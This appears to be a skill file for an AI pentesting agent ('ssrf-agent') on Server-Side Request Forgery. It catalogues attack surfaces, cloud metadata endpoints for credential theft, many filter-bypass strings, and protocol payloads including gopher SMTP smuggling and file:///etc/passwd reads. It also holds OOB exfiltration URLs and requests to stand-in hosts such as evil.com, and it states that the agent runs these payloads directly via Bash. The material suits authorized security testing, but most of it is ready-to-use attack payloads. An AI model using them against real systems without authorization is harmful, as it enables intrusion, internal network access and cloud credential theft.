---
name: ssrf
description: Server-Side Request Forgery detection, filter-bypass, and exploitation — cloud metadata theft, internal network access, blind SSRF via OOB, and protocol abuse
---

# Server-Side Request Forgery (SSRF)

SSRF happens when an attacker manipulates a server into making HTTP (or other-protocol) requests
to an unintended location — because the server processes a user-supplied URL, IP, or hostname
without proper validation. Common exploitation paths: cloud metadata theft, internal file
disclosure, internal network discovery/port scanning, and sending crafted requests to internal-only
services (sometimes escalating to RCE on another internal host).

Example: `url = input("Enter URL:"); response = requests.get(url)` — an attacker supplies
`http://169.254.169.254/latest/meta-data/` and the server fetches AWS EC2 metadata on their behalf.

## Attack Surface

**Direct URL parameters** — the most obvious case. Any parameter (query string or body) that
accepts a URL or path:
- Common names: `?url=`, `?uri=`, `?link=`, `?src=`, `?destination=`, `?path=`, `?endpoint=`
- Real-world features: "translate this page," "check this link," "save an offline copy of a page"

**File import/upload features** — anything where the server fetches a file instead of you
uploading it directly:
- "Upload avatar from URL" — server downloads an image on your behalf
- Image processing services (resizing, filters)
- XML/SVG processing — if the app accepts XML/SVG, XXE can be used to force an SSRF request

**Export & document generation** — one of the most productive places to find blind SSRF:
- HTML-to-PDF conversion ("export invoice," "download report"): the server renders HTML into a
  PDF, so injecting `<img src="http://your-server.com">` or `<link rel="stylesheet" href="...">`
  makes the renderer fetch attacker-controlled resources
- Any feature on the page that pulls in data from an external source

**Webhooks & integrations** — modern apps talk to other services constantly:
- Webhook/callback URL fields (e.g. "notify me at this URL when payment succeeds")
- Third-party integrations (Slack, GitHub, Trello, etc.)

**Hidden headers** — some backends (analytics/monitoring tools especially) read certain headers
and silently visit the URLs in them:
- `Referer` — server may visit the referring URL to see where traffic came from
- Proxy headers: `X-Forwarded-For`, `X-Forwarded-Host`, `Host`

**Internal API paths / reverse proxies** — in microservice architectures, a path segment is
sometimes used to route requests internally:
- Example: `/api/v1/proxy?path=/users` → try `/api/v1/proxy?path=http://localhost:80`

**API-specific surface** — when targeting an API for SSRF, look for requests that:
- Include full URLs or URL paths in the POST body or request parameters
- Include URLs in request headers (e.g. `Referer`)
- Accept user input that could lead to the server retrieving a resource on the user's behalf

**Blind-SSRF-prone features** (no response content shown back to you): avatar-from-URL import,
background report generation, webhook dispatch, video/media processing pipelines.

**Recon for hidden SSRF-prone paths via the Wayback Machine** — don't rely only on what's visible
on the site today:
1. Pull the domain's full historical URL list: `waybackurls`, `gau`, or directly:
   `https://web.archive.org/cdx/search/cdx?url=*.[target].com/*&output=text&fl=original&collapse=urlkey`
2. Grep the pulled URLs for SSRF-relevant parameter names: `url=`, `src=`, `link=`, `proxy=`,
   `fetch=`
3. Live-test old parameters against the current site with an OOB callback URL — a path removed
   from the UI may still be live in the backend

## Detection Techniques

**1. Baseline test.** Before anything else, submit a legitimate, allowed URL (e.g. an image URL
from the target's own domain, if the feature is an avatar upload). Confirm the feature works
normally and you know what a success response looks like (`200 OK`, image appears, etc.) — you
need this baseline to recognize a deviation later.

**2. Blacklist probing.** Submit a completely unrelated external URL (e.g. `http://example.com/test`
or a Burp Collaborator / Interactsh URL).
- **Request succeeds (server interacts with the external URL):** strong signal the protection is
  **blacklist-based** — it accepted your random URL, so your job now is just avoiding the specific
  banned words/patterns (`localhost`, `127.0.0.1`, `aws`, `internal`, etc.)
- **Request fails (error or rejection):** strong signal the server uses a **whitelist** or a strict
  IP filter, since it rejected a totally unrelated external URL

**3. Whitelist confirmation** (if the blacklist probe failed). Go back to the legitimate allowed
URL and make small modifications to see exactly where the filter reacts:
- Add a random path: `http://target.com/image.png/random`
- Add a query param: `http://target.com/image.png?test=1`
- Try a fake subdomain: `http://fake.target.com/image.png`

If the filter rejects even these small, domain-preserving tweaks, it's a **strict whitelist** —
pivot to hunting for an **Open Redirect** within the allowed domain, or a **URL parsing
inconsistency** between the filter and the actual fetcher.

**4. Protocol fuzzing.** Some filters only pattern-match strings and never check the scheme at
all. Instead of `http://`, try `file:///etc/passwd`, `gopher://127.0.0.1:80/`,
`dict://127.0.0.1:11211/`. If an alternate protocol succeeds, the filter is a weak blacklist that
never considered non-HTTP schemes.

**5. Error message analysis.** The rejection response often tells you the filter type:
- `400 Bad Request` / "Invalid Domain" / "Domain not allowed" → usually **whitelist**
- `403 Forbidden` / "Access to internal networks is blocked" → **blacklist** (it recognized an
  internal-network pattern specifically)
- `500 Internal Server Error` or severe slowness then timeout → the URL may have *passed* the
  filter but the server failed to fetch the resource, or the internal resource didn't respond —
  ambiguous on its own, don't treat it as confirmed bypass without corroborating evidence

**Quick mnemonic**: throw one random external URL → accepted ⇒ blacklist (bypass by wordplay);
rejected ⇒ whitelist (look for Open Redirect or parser inconsistencies).

**Blind SSRF confirmation via OOB.**
1. Generate a unique callback with Burp Collaborator or Interactsh (e.g. `http://unique-id.oast.me`)
2. Inject it into the target parameter (e.g. `{"url": "http://unique-id.oast.me"}`) and send
3. **Confirmation**: an inbound HTTP or DNS hit on your OOB server proves the backend actually
   visited the URL
4. **Escalation**: if the server evaluates/merges internal variables into the request, try blind
   exfiltration by appending them to the callback URL: `http://your-server.com/?data=[INTERNAL_DATA]`

## Exploitation & Validation

### Cloud metadata endpoints (once you have any SSRF primitive)

| Cloud | Endpoint | Required headers | Notes |
|---|---|---|---|
| AWS IMDSv1 | `http://169.254.169.254/latest/meta-data/iam/security-credentials/` | none | direct GET, easiest to exploit |
| AWS IMDSv2 | `http://169.254.169.254/latest/api/token` (PUT), then use the token | `X-aws-ec2-metadata-token: <token>` | blocks plain SSRF; also reduces the hop limit |
| GCP | `http://metadata.google.internal/computeMetadata/v1/` | `Metadata-Flavor: Google` | header is mandatory; `http://metadata` also works as a shorthand |
| Azure | `http://169.254.169.254/metadata/instance?api-version=2021-02-01` | `Metadata: true` | header mandatory, except `/metadata/v1/instanceinfo` which works without it |
| Azure WireServer | `http://168.63.129.16/machine/` | — | internal VM config endpoint |
| DigitalOcean | `http://169.254.169.254/metadata/v1/` | — | no header needed |
| Alibaba | `http://100.100.100.200/latest/meta-data/` | — | |
| AWS ECS | `http://169.254.170.2/v2/credentials/<GUID>` | — | needs the GUID from an env var |

Identify the hosting provider from response/recon data before picking which metadata endpoint to
try.

### Blacklist bypass techniques

- **IP shorthand**: `127.1` instead of `127.0.0.1` (the OS zero-fills it)
- **Double URL encoding of a blocked path segment**: encode `a` twice → `%2561`, so `admin`
  becomes `/%2561dmin`
- **Combined**: `http://127.1/%2561dmin`
- **Zero IP**: `http://0/` or `http://0.0.0.0/` — Linux routes these to the local machine
- **Rare-but-valid address forms** (dropped zeros): `http://127.1`, `http://127.0.1`
- **127.0.0.0/8 CIDR**: the entire `/8` range is loopback — `http://127.127.127.127`,
  `http://127.0.1.3`, `http://127.0.0.0` all resolve locally
- **Encoded IP** — decimal: `http://2130706433/` = `127.0.0.1`, `http://3232235521/` =
  `192.168.0.1`, `http://2852039166/` = `169.254.169.254`; octal: `http://0177.0.0.1/`,
  `http://o177.0.0.1/`, `http://0o177.0.0.1/`, `http://q177.0.0.1/` (implementations differ on
  which octal prefix they accept); hex: `http://0x7f000001` = `127.0.0.1`,
  `http://0xa9fea9fe` = `169.254.169.254`
- **Domain-based localhost redirects**: `localtest.me` → `::1`, `localh.st` → `127.0.0.1`,
  `spoofed.[BURP_COLLABORATOR]`, `spoofed.redacted.oastify.com`; `nip.io` wildcard DNS maps
  `<anything>.<ip>.nip.io` to `<ip>` — e.g. `company.127.0.0.1.nip.io` → `127.0.0.1`
- **IPv6 forms**: unspecified `http://[::]:80/`; loopback `http://[0000::1]:80/`; IPv4-mapped
  `http://[0:0:0:0:0:ffff:127.0.0.1]`, `http://[::ffff:127.0.0.1]`; also try hostnames
  `ip6-localhost` / `ip6-loopback` (present in `/etc/hosts` on Linux, only works if the target
  server is listening on IPv6)
- **`.localhost` TLD**: any arbitrary subdomain of `.localhost` resolves to loopback, e.g.
  `PayloadsAllTheThings.localhost`

### Whitelist bypass via URL structure manipulation

- **Userinfo/credentials trick**: `http://localhost@target.com` — filter sees the allowed domain,
  fetcher connects to `localhost`
- **Fragment trick**: `http://localhost#@target.com` — some clients (e.g. curl) treat everything
  after `#` as a fragment and ignore it for the connection target
- **Double-encoded fragment**: if `#` itself is rejected, encode it twice as `%2523` —
  full example: `http://localhost%2523@target.com/admin`
- **Multiple `@`**: `http://foo@127.0.0.1:80@target.com/`
- **Unicode normalization**: full-width Japanese dot `。` instead of `.` (`http://127。0。0。1`)
  to dodge a naive dot-blocklist; full-width `ＮＮ` instead of `..` for path traversal
  (`http://target.com/sandbox/ＮＮ/passwd`) — common and effective against Node.js apps
- **Space injection**: `http://foo@127.0.0.1 @target.com/` — exploits parsing quirks in libraries
  like curl or Python's `urllib`
- **Extension bypass**: append a fake extension after `#` or `?` to satisfy a surface-level
  extension check: `file:///etc/passwd#.js`
- **Chaining with an Open Redirect** (strict whitelist that only allows same-domain URLs, but the
  same domain has its own redirect feature like `next=`, `path=`, `redirect=`):
  1. Prove the redirect works with an external URL: `/product/nextProduct?path=http://google.com`
  2. Chain it: point the redirect at your real internal target through the protected SSRF param,
     e.g. `stockApi=/product/nextProduct?path=http://192.168.0.12:8080/admin`
  3. URL-encode the chained `?`, `=`, `&` characters so the outer request doesn't misparse them
     (Burp Suite: `Ctrl+U`)

### URL parser inconsistency bypass

Different libraries parse ambiguous multi-`@`/backslash URLs differently — this is a rich bypass
surface (see Orange Tsai's "A New Era of SSRF" research):
```
http://127.1.1.1:80\@127.2.2.2:80/
http://127.1.1.1:80\@@127.2.2.2:80/
http://127.1.1.1:80:\@@127.2.2.2:80/
http://127.1.1.1:80#\@127.2.2.2:80/
http:127.0.0.1/            (missing "//" — some parsers normalize this to http://127.0.0.1/)
```
Example of divergence for `http://1.1.1.1 &@2.2.2.2# @3.3.3.3/`: Python `urllib2` treats `1.1.1.1`
as the destination; `requests` and browsers redirect to `2.2.2.2`; `urllib` resolves to `3.3.3.3`.
Test the same crafted URL through every layer involved (validator vs. actual fetcher) — the
mismatch is the vulnerability.

**PHP `filter_var()` bypass** (PHP ≤7.0.25-era `FILTER_VALIDATE_URL` quirks):
`http://test???test.com`, `0://evil.com:80;http://google.com:80/`.

### Redirect & DNS-rebinding bypasses

- **Redirect-based bypass**: host a redirect on a whitelisted domain that 30x's to the real
  internal target; use `307`/`308` to preserve HTTP method and body across the hop. To avoid
  standing up your own redirect infrastructure, a hosted redirector service can generate one-off
  redirect URLs for you (see References).
- **DNS rebinding**: use a domain that resolves to a different IP on alternating lookups (a
  rebinding utility service handles this — see References), verify the flip with `nslookup`
  before relying on it; useful against apps that validate the URL, then fetch it in a separate
  step (TOCTOU).

### Protocol/scheme exploitation (once you have any request primitive)

- **`file://`** — read local files: `file:///etc/passwd`, `file://\/\/etc/passwd`
- **`http://`** — arbitrary web fetch / internal port scanning:
  `ssrf.php?url=http://127.0.0.1:22`, `:80`, `:443`
- **`gopher://`** — craft raw TCP payloads to text-based protocols, e.g. SMTP:
  `gopher://localhost:25/_MAIL%20FROM:<attacker@example.com>%0D%0A` — very high-value against
  Redis/Memcache/FastCGI-style internal services
- **`dict://`** — probe DICT-protocol services: `dict://<user>;<auth>@<host>:<port>/d:<word>:<database>:<n>`,
  e.g. `ssrf.php?url=dict://attacker:11111/`
- **`sftp://`** — `ssrf.php?url=sftp://evil.com:11111/`
- **`tftp://`** (UDP) — `ssrf.php?url=tftp://evil.com:12346/TESTUDPPACKET`
- **`ldap://`** — `ssrf.php?url=ldap://localhost:11211/%0astats%0aquit` (smuggling
  Memcache-style commands through an LDAP-labeled sink)
- **`netdoc://`** — Java wrapper useful when a payload needs literal `\n`/`\r` that other schemes
  choke on: `ssrf.php?url=netdoc:///etc/passwd`
- **`jar:scheme://domain/path!/`** — fully blind (no output), e.g. `jar:http://127.0.0.1!/`,
  `jar:https://127.0.0.1!/`, `jar:ftp://127.0.0.1!/`

### Inner-parser SSRF (when the direct path/URL param is well-protected)

If the endpoint blocks localhost/internal URLs directly, embed the malicious URL **inside the
content of an uploaded file** instead — e.g. `m3u8` playlist content saved with an `.mp3`
extension, or SVG markup inside a `.jpg` — to trick the library that actually parses the file
(FFmpeg, ImageMagick, etc.) into making the request on your behalf, bypassing the
path/extension-level filter entirely.

### SSRF via document/PDF renderers (often blind)

Any feature that outputs a PDF/report where you control some of the input text (name, template
title, address field, etc.):
1. Inject HTML/CSS into those fields:
   `<iframe src="http://169.254.169.254/latest/meta-data/"></iframe>`,
   `<img src="http://127.0.0.1:8080/admin">`, or
   `<link rel="attachment" href="file:///etc/passwd">`
2. Download and open the resulting PDF — if internal data (cloud secrets, localhost content)
   appears printed inside it, you've achieved SSRF through the renderer.

### SSRF redirect-status bypass

If the app blocks normal `301`/`302` redirects on a webhook/callback path, stand up your own
responder returning `303 See Other` or `307`/`308` instead — some implementations only special-case
the two most common redirect codes.

### Post-SSRF impact / escalation catalog

**Reachable via plain HTTP(s)** (often exploitable purely blind, chained via known gadget chains —
see References): Elasticsearch, WebLogic, Hashicorp Consul, Shellshock-vulnerable CGI, Apache
Druid, Apache Solr, PeopleSoft, Apache Struts, JBoss, Confluence, Jira, other Atlassian products,
OpenTSDB, Jenkins, Hystrix Dashboard, W3 Total Cache, Docker (daemon API), GitLab's Prometheus
Redis Exporter.

**Reachable via Gopher** (raw protocol crafting): Redis, Memcache, Apache Tomcat.

**SSRF → XSS upgrade**: when the SSRF has no direct high-value impact (segmented network, no file
read, response not reflected), try uploading/serving an SVG containing JavaScript through the
SSRF'd fetch path — some renderers execute it, turning a low-impact SSRF into stored/reflected XSS.

## False Positives

- A `500`/timeout after submitting a modified URL is **ambiguous on its own** — it can mean the
  URL passed the filter but the target host/port didn't respond, not necessarily a confirmed
  bypass. Corroborate with an OOB callback or a differential-timing baseline before calling it a
  finding.
- [Add your own — this section is otherwise still open for your notes.]

## Impact

- Cloud credential/metadata theft (AWS/GCP/Azure/DigitalOcean/Alibaba instance credentials)
- Local file disclosure via `file://`
- Internal network discovery and port scanning
- Sending crafted requests/packets to internal-only services — sometimes escalating to RCE on
  another internal host (via Gopher-smuggled protocols, exposed admin panels, known gadget chains)
- Blind data exfiltration via OOB callback parameters
- Escalation to stored/reflected XSS when direct SSRF impact is limited

## Reporting Notes

[Your own notes on scoring/write-up for SSRF findings go here.]

## References

- PortSwigger SSRF URL-validation bypass cheat sheet:
  `https://portswigger.net/web-security/ssrf/url-validation-bypass-cheat-sheet`
- PayloadsAllTheThings — Server Side Request Forgery:
  `swisskyrepo/PayloadsAllTheThings/Server Side Request Forgery/README.md`
- Orange Tsai — "A New Era of SSRF, Exploiting URL Parser in Trending Programming Languages"
  (referenced above for parser-inconsistency bypasses)
- assetnote/blind-ssrf-chains — gadget chains for blind SSRF post-exploitation
- `nip.io` — wildcard DNS-to-IP service, useful for localhost/internal-IP bypass domains
- `1u.ms` — DNS rebinding utility
- `r3dir.me` (Horlad) — hosted redirect service for redirect-based bypasses without your own
  redirect server
- `references/raw_notes.txt` — your original raw notes this file was organized from

---

Supporting files for this vulnerability class live alongside this README:

- `wordlists/` — SSRF-prone parameter names for parameter mining
- `payloads/` — cloud metadata endpoints, localhost/IP bypass strings, URL-parser bypass strings,
  protocol-scheme payload examples (see the files already seeded here, pulled from the sections
  above)
- `scripts/` — helper scripts (OOB spray tools, etc.) — empty for now, add your own

`ssrf-agent` reads this file first, then checks these three directories and uses whatever it
finds directly via `Bash`.
